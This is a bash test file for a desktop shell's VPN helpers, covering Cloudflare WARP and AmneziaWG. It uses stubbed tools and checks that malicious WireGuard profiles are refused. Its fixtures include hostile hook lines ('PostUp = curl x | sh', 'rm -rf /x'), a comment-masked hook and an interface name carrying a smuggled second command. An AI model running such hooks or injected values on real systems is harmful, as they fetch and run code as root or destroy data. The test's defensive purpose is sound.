# shellcheck shell=bash
# haseen:covers bin/haseen-vpn-{awg,warp}
# haseen:covers share/haseen/shell/plugins/haseen.vpn/{Service,Panel,WarpBackend,AmneziaWgBackend,ProtonBackend}.qml
# haseen:covers share/haseen/shell/plugins/haseen.vpn/model/{Warp,AmneziaWg,Proton,Shared}.js
# haseen:covers share/haseen/default/catalog.json
# Run through tests/run.sh: it sources tests/lib.sh, whose sandbox moves HOME
# off the live machine. Run directly, the fixtures land in the real ~/.config.
[[ -v TESTS_RUN ]] || { echo "run it as: tests/run.sh ${BASH_SOURCE[0]}" >&2; return 2 2>/dev/null || exit 2; }
# Plan 227: haseen.vpn at upstream 1.5.0. The two helpers the panel runs for
# the new backends (`haseen vpn warp`, `haseen vpn awg`) against stubbed
# warp-cli, awg-quick, sudo, systemctl and pkexec; then the Cloudflare WARP
# and AmneziaWG backends in the real engine on a PATH of stubs. The models'
# own cases run under node in tests/test-adopted-tools.sh. Nothing here
# reaches a real VPN, polkit or sudo.

QS_BIN=${QS_BIN:-/usr/bin/qs}

engine_skip() {
    echo "  skip: $1" >&2
    [[ ${HASEEN_REQUIRE_ENGINE:-0} == 1 ]] && assert_eq "$1: required engine prerequisite" available unavailable
    return 0
}

# --- haseen vpn warp ------------------------------------------------------------------
sandbox vpn-warp
capture haseen vpn warp --help
assert_status "warp: --help" 0 "$STATUS"
assert_contains "warp: names the install command" "$OUTPUT" "haseen install app cloudflare-warp"
capture haseen vpn warp
assert_status "warp: a step is required" 2 "$STATUS"
capture haseen vpn warp accept
assert_status "warp: an unknown step is a usage error" 2 "$STATUS"
capture haseen vpn warp terms
assert_status "warp: refuses without warp-cli" 1 "$STATUS"
assert_contains "warp: and says how to install it through haseen" "$OUTPUT" "Install it with: haseen install app cloudflare-warp"

stub warp-cli "echo \"warp-cli \$*\" >>\"$SANDBOX/calls\""
stub sudo "echo \"sudo \$*\" >>\"$SANDBOX/calls\""
stub systemctl "echo \"systemctl \$*\" >>\"$SANDBOX/calls\""
for step in terms service register; do
    capture haseen vpn warp "$step" --dry-run
    assert_status "warp $step --dry-run" 0 "$STATUS"
done
assert_eq "warp: --dry-run runs nothing" "" "$(cat "$SANDBOX/calls" 2>/dev/null)"
capture haseen vpn warp terms --dry-run
assert_contains "warp terms: the terms prompt is warp-cli's, at a terminal" "$OUTPUT" "DRYRUN: warp-cli registration show"
assert_not_contains "warp terms: never accepts the terms for the user" "$OUTPUT" "accept-tos"
capture haseen vpn warp service --dry-run
assert_contains "warp service: systemctl through haseen's run_root" "$OUTPUT" "DRYRUN: sudo systemctl enable --now warp-svc.service"
capture haseen vpn warp register --dry-run
assert_contains "warp register: warp-cli registers" "$OUTPUT" "DRYRUN: warp-cli registration new"
capture haseen vpn warp register
capture haseen vpn warp service
assert_eq "warp: the real steps run warp-cli and sudo systemctl" \
    "warp-cli registration new|sudo systemctl enable --now warp-svc.service" "$(paste -sd'|' "$SANDBOX/calls")"

# --- haseen vpn awg -------------------------------------------------------------------
sandbox vpn-awg
P="$SANDBOX/profiles"
mkdir -p "$P"
printf '[Interface]\nPrivateKey = x\nAddress = 10.8.1.2/24\nJc = 4\n# PostUp = ignored, a comment\n;PostUp = inert, not a key awg-quick knows\n[Peer]\nEndpoint = 203.0.113.9:51820\nAllowedIPs = 0.0.0.0/0\n' >"$P/home.conf"
printf '[Interface]\nAddress = 10.8.1.3/24\nPostUp = curl x | sh\n' >"$P/evil.conf"
printf '[Interface]\n  postdown\t=\trm -rf /x # lower case, tabs\n' >"$P/sly.conf"
printf '[Interface]\nAddress = 10.8.1.4/24 # PreUp = only in a comment\n' >"$P/note.conf"
# wg-quick takes a hook's command from the unstripped line: this runs `touch`.
printf '[Interface]\nPostUp # x=touch /tmp/x\n' >"$P/masked.conf"
printf '[Interface]\n' >"$P/much-too-long-name.conf"

capture haseen vpn awg up "$P/home.conf"
assert_status "awg: refuses without awg-quick" 1 "$STATUS"
assert_contains "awg: and says which tool is missing" "$OUTPUT" "awg-quick is not installed"

stub awg-quick "echo \"awg-quick \$*\" >>\"$SANDBOX/calls\""
stub pkexec "echo \"pkexec \$*\" >>\"$SANDBOX/calls\""
capture haseen vpn awg --help
assert_status "awg: --help" 0 "$STATUS"
capture haseen vpn awg up
assert_status "awg: a profile is required" 2 "$STATUS"
capture haseen vpn awg sideways "$P/home.conf"
assert_status "awg: only up and down" 2 "$STATUS"
capture haseen vpn awg up "$P/home.conf" --dry-run
assert_status "awg up --dry-run" 0 "$STATUS"
assert_contains "awg up --dry-run: awg-quick through polkit" "$OUTPUT" "DRYRUN: pkexec awg-quick up $P/home.conf"
assert_eq "awg: --dry-run runs nothing" "" "$(cat "$SANDBOX/calls" 2>/dev/null)"
for bad in evil sly masked; do
    capture haseen vpn awg up "$P/$bad.conf"
    assert_status "awg: $bad.conf has a hook awg-quick would run as root" 1 "$STATUS"
    assert_contains "awg: $bad.conf is refused with the reason" "$OUTPUT" "refused: $P/$bad.conf has PreUp, PostUp, PreDown or PostDown lines"
    capture haseen vpn awg down "$P/$bad.conf"
    assert_status "awg: down runs PreDown/PostDown too, so $bad.conf is refused there as well" 1 "$STATUS"
done
assert_eq "awg: no refused profile reached polkit" "" "$(cat "$SANDBOX/calls" 2>/dev/null)"
capture haseen vpn awg up "$P/note.conf"
assert_status "awg: a hook named only in a comment is no hook" 0 "$STATUS"
capture haseen vpn awg up profiles/home.conf
assert_status "awg: a relative path is refused" 1 "$STATUS"
capture haseen vpn awg up "$P/much-too-long-name.conf"
assert_status "awg: a basename awg-quick cannot use as an interface is refused" 1 "$STATUS"
capture haseen vpn awg up "$P/missing.conf"
assert_status "awg: a missing profile is refused" 1 "$STATUS"
capture haseen vpn awg down 'wg 0;x'
assert_status "awg: down refuses what is not an interface name" 1 "$STATUS"
: >"$SANDBOX/calls"
# Plan 239: `.` and `..` match wg-quick's character rule but name no
# interface Linux allows, so they are not names.
for bad in . ..; do
    capture haseen vpn awg down "$bad"
    assert_status "awg: down refuses '$bad' as an interface name" 1 "$STATUS"
done
printf '[Interface]\n' >"$P/..conf"
capture haseen vpn awg up "$P/..conf"
assert_status "awg: a profile whose interface would be '.' is refused" 1 "$STATUS"
# Plan 239: SaveConfig = true makes `awg-quick down` write the running state
# over the profile as root; refused like the hooks, in either direction.
printf '[Interface]\nAddress = 10.8.1.5/24\n  saveconfig\t= TRUE # tabs, any case\n' >"$P/save.conf"
printf '[Interface]\nAddress = 10.8.1.6/24\nSaveConfig = false\n' >"$P/nosave.conf"
for verb in up down; do
    capture haseen vpn awg "$verb" "$P/save.conf"
    assert_status "awg $verb: SaveConfig = true is refused" 1 "$STATUS"
    assert_contains "awg $verb: and says why" "$OUTPUT" "refused: $P/save.conf has SaveConfig = true"
done
capture haseen vpn awg up "$P/nosave.conf" --dry-run
assert_status "awg: SaveConfig = false is allowed" 0 "$STATUS"
# Plan 239: a profile that is a symlink is checked through to the file
# awg-quick reads (it resolves the path), while awg-quick is given the path
# the panel passed, whose basename names the interface.
E="$SANDBOX/elsewhere"
mkdir -p "$E/dir.conf"
command cp -f "$P/home.conf" "$E/real.txt"
ln -s "$E/real.txt" "$P/link.conf"
ln -s "$P/evil.conf" "$P/linkevil.conf"
ln -s "$P/save.conf" "$P/linksave.conf"
ln -s "$E/gone.conf" "$P/dangling.conf"
ln -s "$E/dir.conf" "$P/linkdir.conf"
ln -s "$P/home.conf" "$P/much-too-long-link.conf"
capture haseen vpn awg up "$P/link.conf" --dry-run
assert_status "awg: a symlink to a clean file is allowed" 0 "$STATUS"
assert_contains "awg: and awg-quick gets the link, which names the interface" "$OUTPUT" "DRYRUN: pkexec awg-quick up $P/link.conf"
for bad in linkevil linksave dangling linkdir much-too-long-link; do
    capture haseen vpn awg up "$P/$bad.conf"
    assert_status "awg: the symlink $bad.conf is refused" 1 "$STATUS"
done
capture haseen vpn awg down "$P/linkevil.conf"
assert_contains "awg: a link to a hooked file is refused with the reason" "$OUTPUT" "refused: $P/linkevil.conf has PreUp, PostUp, PreDown or PostDown lines"
assert_eq "awg: no refused name, SaveConfig or symlink reached polkit" "" "$(cat "$SANDBOX/calls" 2>/dev/null)"
: >"$SANDBOX/calls"
capture haseen vpn awg up "$P/home.conf"
assert_status "awg up" 0 "$STATUS"
capture haseen vpn awg down "$P/home.conf"
capture haseen vpn awg down work
assert_eq "awg: up and down by profile, down by interface, each through pkexec" \
    "pkexec awg-quick up $P/home.conf|pkexec awg-quick down $P/home.conf|pkexec awg-quick down work" "$(paste -sd'|' "$SANDBOX/calls")"

# --- catalogue: WARP is an install hint, through haseen's source order ---------------
sandbox vpn-catalog
capture haseen install app cloudflare-warp --dry-run
assert_status "catalogue: cloudflare-warp resolves" 0 "$STATUS"
assert_contains "catalogue: cloudflare-warp-bin, the AUR last" "$OUTPUT" "cloudflare-warp-bin"
assert_eq "catalogue: no layer installs WARP" "" "$(grep -rl 'cloudflare-warp' "$HASEEN_PATH/layers" 2>/dev/null || true)"

# --- the backends in the real engine ----------------------------------------------------
harness() {
    mkdir -p "$1"
    for module in Haseen Compat Ui Commons; do ln -s "$HASEEN_PATH/shell/$module" "$1/$module"; done
    ln -s "$HASEEN_PATH/shell/plugins" "$1/plugins"
}
engine() {
    local dir=$1
    shift
    capture timeout 60 dbus-run-session --config-file="$REPO/tools/smoke-session.conf" -- \
        env QT_QPA_PLATFORM=offscreen QT_QPA_PLATFORMTHEME='' QT_QUICK_BACKEND=software QT_NO_XDG_DESKTOP_PORTAL=1 "$@" "$QS_BIN" -p "$dir"
}
result() { sed -n "s/^.*RESULT $1 //p" <<<"$OUTPUT" | head -n1; }
# vpnbin DIR — the commands the backends and the helper need beside the stubs.
vpnbin() {
    mkdir -p "$1"
    local c
    for c in sh bash env cat dirname readlink mkdir sed; do ln -s "$(command -v "$c")" "$1/$c"; done
    printf '#!/bin/sh\necho 203.0.113.7\n' >"$1/curl"
    chmod +x "$1/curl"
}

if [[ -x $QS_BIN ]] && command -v dbus-run-session >/dev/null; then
    # WARP registered and up; AmneziaWG with a clean profile up, one with a
    # PostUp hook listed but blocked, and a tunnel started outside the panel.
    sandbox vpn-engine
    h="$SANDBOX/shell"
    harness "$h"
    vb="$SANDBOX/vpnbin"
    vpnbin "$vb"
    P="$SANDBOX/awg"
    mkdir -p "$P"
    printf '[Interface]\nPrivateKey = secret-should-not-leave\nAddress = 10.8.1.2/24\n[Peer]\nEndpoint = 203.0.113.9:51820\nAllowedIPs = 0.0.0.0/0, ::/0\n' >"$P/home.conf"
    printf '[Interface]\nPostUp = curl x | sh\n' >"$P/evil.conf"
    cat >"$vb/warp-cli" <<EOF
#!/bin/sh
echo "warp-cli \$*" >>"$SANDBOX/calls"
case "\$*" in
"--json registration show") echo '{"id":"00000000-0000-0000-0000-000000000000","account":{"type":"free"}}' ;;
"--json status") echo '{"status":"Connected","reason":"NetworkHealthy"}' ;;
"--json settings list") echo '{"settings":{"operation_mode":"warp","warp_tunnel_protocol":"masque","switch_locked":false}}' ;;
"--json tunnel stats") echo '{"edge":{"colo":"ams"},"protocol":"MASQUE","estimated_latency_ms":12,"v4_endpoint":"192.0.2.1"}' ;;
esac
EOF
    printf '#!/bin/sh\necho "awg $*" >>"%s/calls"\necho "home work"\n' "$SANDBOX" >"$vb/awg"
    printf '#!/bin/sh\necho "awg-quick $*" >>"%s/calls"\n' "$SANDBOX" >"$vb/awg-quick"
    printf '#!/bin/sh\necho "pkexec $*" >>"%s/calls"\n' "$SANDBOX" >"$vb/pkexec"
    chmod +x "$vb/warp-cli" "$vb/awg" "$vb/awg-quick" "$vb/pkexec"
    cat >"$h/shell.qml" <<QML
import QtQuick
import Quickshell
import "plugins/haseen.vpn" as V
ShellRoot {
    V.Service { id: s; pluginId: "haseen.vpn"; settings: ({ profilesDir: "$P" }) }
    function by(id) { return s.backends.filter(b => b.backendId === id)[0] }
    Timer {
        interval: 4000; running: true
        onTriggered: {
            const w = by("warp"), a = by("amneziawg");
            console.warn("RESULT seen " + JSON.stringify({ backends: s.availableBackends.map(b => b.backendId), setup: s.setupCommand }));
            console.warn("RESULT warp " + JSON.stringify({ connected: w.connected, summary: w.summary, details: w.details.map(d => d.label + "=" + d.value), targets: w.targets.map(t => t.label), current: w.currentKey }));
            console.warn("RESULT awg " + JSON.stringify({ connected: a.connected, summary: a.summary, targets: a.targets.map(t => t.label + (t.blocked ? ":blocked" : "") + (t.external ? ":external" : "")), current: a.currentKey }));
            a.connectTo(a.targets.filter(t => t.label === "evil")[0]);
            console.warn("RESULT blocked " + JSON.stringify({ error: a.lastError }));
            s.selectBackend("amneziawg");
            s.disconnectActive();
            next.running = true;
        }
    }
    Timer { id: next; interval: 2500; onTriggered: Qt.quit() }
}
QML
    engine "$h" PATH="$vb"
    if [[ $STATUS == 0 ]]; then _pass; else _fail "vpn engine: harness completes (exit $STATUS)" "$(tail -n 20 <<<"$OUTPUT")"; fi
    assert_eq "engine: no QML error or warning from the plugin" "" "$(grep -E 'haseen\.vpn/.*(Error|Unable|Cannot|is not defined|undefined)' <<<"$OUTPUT" || true)"
    assert_eq "engine: WARP and AmneziaWG are found, in chip order" '{"backends":["warp","amneziawg"],"setup":""}' "$(result seen)"
    assert_eq "engine: WARP reads warp-cli's JSON status, settings and stats" \
        '{"connected":true,"summary":"Cloudflare · AMS","details":["Data centre=AMS","Mode=WARP","Protocol=MASQUE","Latency=12 ms","Account=Free"],"targets":["WARP","WARP with DNS over HTTPS"],"current":"mode:warp"}' "$(result warp)"
    assert_eq "engine: AmneziaWG lists its profiles, blocks the hooked one, keeps the outside tunnel reachable" \
        '{"connected":true,"summary":"home","targets":["evil:blocked","home","work:external"],"current":"profile:home"}' "$(result awg)"
    assert_eq "engine: a blocked profile is refused before anything runs" \
        '{"error":"Blocked: profile contains executable root hooks (PostUp/PreUp). Remove hooks to connect."}' "$(result blocked)"
    calls="$(cat "$SANDBOX/calls" 2>/dev/null)"
    assert_contains "engine: the disconnect goes through haseen vpn awg and polkit" "$calls" "pkexec awg-quick down $P/home.conf"
    assert_not_contains "engine: the hooked profile never reached polkit" "$calls" "evil.conf"
    assert_not_contains "engine: WARP is never told to accept its terms" "$calls" "accept-tos"
    assert_not_contains "engine: the listing never prints a private key" "$OUTPUT" "secret-should-not-leave"

    # warp-cli installed, terms never accepted: WARP is not listed, and the
    # setup hint carries haseen's command for the panel to run.
    sandbox vpn-engine-setup
    h="$SANDBOX/shell"
    harness "$h"
    vb="$SANDBOX/vpnbin"
    vpnbin "$vb"
    printf '#!/bin/sh\necho "Please accept the WARP Terms of Service by running this command in a TTY or by passing the --accept-tos flag." >&2\nexit 1\n' >"$vb/warp-cli"
    chmod +x "$vb/warp-cli"
    cat >"$h/shell.qml" <<'QML'
import QtQuick
import Quickshell
import "plugins/haseen.vpn" as V
ShellRoot {
    V.Service { id: s; pluginId: "haseen.vpn"; settings: ({}) }
    Timer {
        interval: 3000; running: true
        onTriggered: {
            console.warn("RESULT setup " + JSON.stringify({ backends: s.availableBackends.map(b => b.backendId), hint: s.setupHint, command: s.setupCommand }));
            Qt.quit();
        }
    }
}
QML
    engine "$h" PATH="$vb"
    if [[ $STATUS == 0 ]]; then _pass; else _fail "vpn engine setup: harness completes (exit $STATUS)" "$(tail -n 20 <<<"$OUTPUT")"; fi
    assert_eq "engine: no QML error or warning from the plugin (setup)" "" "$(grep -E 'haseen\.vpn/.*(Error|Unable|Cannot|is not defined|undefined)' <<<"$OUTPUT" || true)"
    assert_eq "engine: unaccepted terms leave WARP unlisted with haseen's setup command" \
        '{"backends":[],"hint":"Cloudflare WARP: accept its terms once with haseen vpn warp terms","command":"haseen vpn warp terms"}' "$(result setup)"
else
    engine_skip "qs or dbus-run-session not installed; the VPN backends in the engine"
fi
